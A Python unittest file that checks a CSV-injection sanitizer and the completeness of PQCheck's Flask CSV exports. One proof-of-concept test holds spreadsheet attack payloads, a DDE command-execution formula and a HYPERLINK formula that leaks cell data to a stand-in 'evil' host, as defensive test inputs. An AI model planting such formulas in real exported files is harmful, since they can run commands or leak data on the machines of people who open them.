"""Regression and CSV data-integrity tests for PQCheck exports."""
import csv
import io
import unittest

from csv_sanitizer import sanitize_csv_value, sanitize_csv_row


class TestCSVSanitizer(unittest.TestCase):
    @staticmethod
    def parse_csv(response):
        return list(csv.reader(io.StringIO(response.get_data(as_text=True))))

    def test_dangerous_formula_prefixes(self):
        for value in ["=1+1", "+1+1", "-1+1", "@SUM(1,2)", "\t=1+1", "\r=1+1", "\n=1+1"]:
            with self.subTest(value=repr(value)):
                self.assertEqual(sanitize_csv_value(value), "'" + value)

    def test_safe_values(self):
        for value in ["normal_text", "openssl", "1.2.3", "repository-name", "", "Hello, World"]:
            with self.subTest(value=value):
                self.assertEqual(sanitize_csv_value(value), value)

    def test_non_string_values(self):
        for value in [123, 45.67, None, True]:
            with self.subTest(value=value):
                self.assertEqual(sanitize_csv_value(value), value)

    def test_sanitize_csv_row(self):
        self.assertEqual(
            sanitize_csv_row(["dependencies", "=malicious_formula", "1.0.0", "@SUM(1,2)"]),
            ["dependencies", "'=malicious_formula", "1.0.0", "'@SUM(1,2)"],
        )

    def test_leading_whitespace_formula(self):
        self.assertEqual(sanitize_csv_value(" =1+1"), "' =1+1")

    def test_csv_writer_output(self):
        output = io.StringIO()
        csv.writer(output).writerow(sanitize_csv_row(["dependencies", "=1+1", " @SUM(1,2)", "normal_value"]))
        output.seek(0)
        self.assertEqual(next(csv.reader(output)), ["dependencies", "'=1+1", "' @SUM(1,2)", "normal_value"])

    def test_crypto_csv_endpoint(self):
        from flask import Flask
        from crypto import crypto_bp
        app = Flask(__name__)
        app.register_blueprint(crypto_bp)
        payload = {"result": {"repo": "=1+1", "dependencies": [{"name": "@SUM(1,2)", "version": "1.0.0"}]}}
        with app.test_client() as client:
            response = client.post("/crypto/export/csv", json=payload)
        self.assertEqual(response.status_code, 200)
        csv_content = response.get_data(as_text=True)
        self.assertIn("'=1+1", csv_content)
        self.assertIn("'@SUM(1,2)", csv_content)

    def test_dependency_csv_endpoint(self):
        from flask import Flask
        from dependency import dependency_bp
        app = Flask(__name__)
        app.register_blueprint(dependency_bp)
        payload = {
            "dependencies": [{"name": "=1+1", "version": "1.0.0"}],
            "crypto_dependencies": [{"name": "@SUM(1,2)", "normalized": "openssl", "type": "library", "github_repo": "example/repo"}],
            "dependency_migration_advice": " +1+1",
        }
        with app.test_client() as client:
            response = client.post("/dependency/export/csv", json=payload)
        self.assertEqual(response.status_code, 200)
        csv_content = response.get_data(as_text=True)
        self.assertIn("'=1+1", csv_content)
        self.assertIn("'@SUM(1,2)", csv_content)
        self.assertIn("' +1+1", csv_content)

    def test_control_character_prefixes(self):
        for value in ["\v=1+1", "\f=1+1", "\x00=1+1", " \t=1+1", "\r\n@SUM(1,2)"]:
            with self.subTest(value=repr(value)):
                self.assertEqual(sanitize_csv_value(value), "'" + value)

    def test_original_csv_injection_poc(self):
        from flask import Flask
        from crypto import crypto_bp
        app = Flask(__name__)
        app.register_blueprint(crypto_bp)
        payload = {
            "result": {
                "repo": "=cmd|'/C calc'!A1",
                "dependencies": [{
                    "name": '=HYPERLINK("[http://evil/"&A1,"x")',
                    "version": "+1",
                }],
            }
        }
        with app.test_client() as client:
            response = client.post("/crypto/export/csv", json=payload)
        self.assertEqual(response.status_code, 200)
        rows = self.parse_csv(response)
        self.assertIn(["summary", "repo", "'=cmd|'/C calc'!A1"], rows)
        self.assertIn(["dependencies", '\'=HYPERLINK("[http://evil/"&A1,"x")', "'+1"], rows)

    def test_mixed_whitespace_prefixes(self):
        for value in [" \t=1+1", "\t +1+1", "\r\n@SUM(1,2)", " \t-1+1"]:
            with self.subTest(value=repr(value)):
                self.assertEqual(sanitize_csv_value(value), "'" + value)

    def test_unicode_whitespace_prefix(self):
        for value in ["\u00a0=1+1", "\u2003@SUM(1,2)"]:
            with self.subTest(value=repr(value)):
                self.assertEqual(sanitize_csv_value(value), "'" + value)

    def test_whitespace_only_values(self):
        for value in ["", " ", "  ", "\v\f"]:
            with self.subTest(value=repr(value)):
                self.assertEqual(sanitize_csv_value(value), value)

    def test_multiple_malicious_fields(self):
        self.assertEqual(
            sanitize_csv_row(["=1+1", "+2", "-3", "@SUM(1,2)", "normal_value"]),
            ["'=1+1", "'+2", "'-3", "'@SUM(1,2)", "normal_value"],
        )

    def test_csv_special_characters(self):
        row = ['=SUM(1,2)', '=HYPERLINK("example","x")', 'Normal "text"', "normal,value", "normal\ntext"]
        output = io.StringIO()
        csv.writer(output).writerow(sanitize_csv_row(row))
        output.seek(0)
        self.assertEqual(
            next(csv.reader(output)),
            ["'=SUM(1,2)", '\'=HYPERLINK("example","x")', 'Normal "text"', "normal,value", "normal\ntext"],
        )

    def test_crypto_csv_complete_data_integrity(self):
        """Verify every expected crypto CSV row, its order, and its three columns."""
        from flask import Flask
        from crypto import crypto_bp
        app = Flask(__name__)
        app.register_blueprint(crypto_bp)
        scalar_values = {
            "repo": "normal/repository", "rating": "A", "last_push": "2026-01-01",
            "latest_release": "v1.2.3", "contributors": "5", "security": "reviewed",
            "ci": "passing", "pqc": "ready", "category": "library",
            "pqc_info": "normal,quoted", "detected": "yes", "topics": 'crypto "tools"',
            "dependency_count": 2,
        }
        payload = {"result": {
            **scalar_values,
            "dependencies": [
                {"name": "openssl", "version": "3.0.0"},
                {"name": "=SUM(1,2)", "version": "2.0.0"},
            ],
            "crypto_dependencies": [
                {"name": "libcrypto", "version": "1.0", "type": "library"},
                {"name": "@danger", "version": "2.0", "type": "tool"},
            ],
            "metric_sources": {
                "rating": {"source": "scanner", "confidence": "high"},
                "security": {"source": "=source", "confidence": "medium"},
            },
            "ai_assessment": "Normal recommendation",
        }}
        with app.test_client() as client:
            response = client.post("/crypto/export/csv", json=payload)
        self.assertEqual(response.status_code, 200)
        rows = self.parse_csv(response)
        scalar_order = [
            "repo", "rating", "last_push", "latest_release", "contributors", "security",
            "ci", "pqc", "category", "pqc_info", "detected", "topics", "dependency_count",
        ]
        expected = [["section", "field", "value"]]
        expected.extend(["summary", key, str(scalar_values[key])] for key in scalar_order)
        expected.extend([
            ["dependencies", "openssl", "3.0.0"],
            ["dependencies", "'=SUM(1,2)", "2.0.0"],
        ])
        # crypto.py serializes each complete crypto-dependency object as JSON.
        import json
        for dep in payload["result"]["crypto_dependencies"]:
            name = dep["name"]
            expected.append(["crypto_dependencies", "'" + name if name.startswith("@") else name,
                             json.dumps(dep, ensure_ascii=True, sort_keys=True)])
        expected.extend([
            ["metric_sources", "rating", "source=scanner; confidence=high"],
            ["metric_sources", "security", "source==source; confidence=medium"],
            ["ai", "assessment", "Normal recommendation"],
        ])
        self.assertEqual(rows, expected)
        self.assertTrue(all(len(row) == 3 for row in rows))

    def test_dependency_csv_complete_data_integrity(self):
        """Verify all dependency CSV sections, row order, and five columns."""
        from flask import Flask
        from dependency import dependency_bp
        app = Flask(__name__)
        app.register_blueprint(dependency_bp)
        payload = {
            "dependencies": [
                {"name": "requests", "version": "2.31.0"},
                {"name": "=SUM(1,2)", "version": "1.0.0"},
            ],
            "crypto_dependencies": [
                {"name": "openssl", "normalized": "OpenSSL", "type": "library", "github_repo": "example/openssl"},
                {"name": "@SUM(1,2)", "normalized": "crypto", "type": "tool", "github_repo": "example/crypto"},
            ],
            "maintenance": [
                {"repo": "example/one", "rating": "A", "category": "healthy", "last_push": "2026-01-01", "ai_assessment": "Normal"},
                {"repo": "example/two", "rating": "B", "category": "review", "last_push": "2026-02-02", "ai_assessment": "=unsafe"},
            ],
            "dependency_migration_advice": "Upgrade safely, then retest.",
        }
        with app.test_client() as client:
            response = client.post("/dependency/export/csv", json=payload)
        self.assertEqual(response.status_code, 200)
        rows = self.parse_csv(response)
        expected = [
            ["section", "name", "value1", "value2", "value3"],
            ["dependencies", "requests", "2.31.0", "", ""],
            ["dependencies", "'=SUM(1,2)", "1.0.0", "", ""],
            ["crypto_dependencies", "openssl", "OpenSSL", "library", "example/openssl"],
            ["crypto_dependencies", "'@SUM(1,2)", "crypto", "tool", "example/crypto"],
            ["maintenance", "example/one", "A", "healthy", "2026-01-01"],
            ["maintenance_ai", "example/one", "Normal", "", ""],
            ["maintenance", "example/two", "B", "review", "2026-02-02"],
            ["maintenance_ai", "example/two", "'=unsafe", "", ""],
            ["dependency_migration_advice", "summary", "Upgrade safely, then retest.", "", ""],
        ]
        self.assertEqual(rows, expected)
        self.assertTrue(all(len(row) == 5 for row in rows))


if __name__ == "__main__":
    unittest.main()
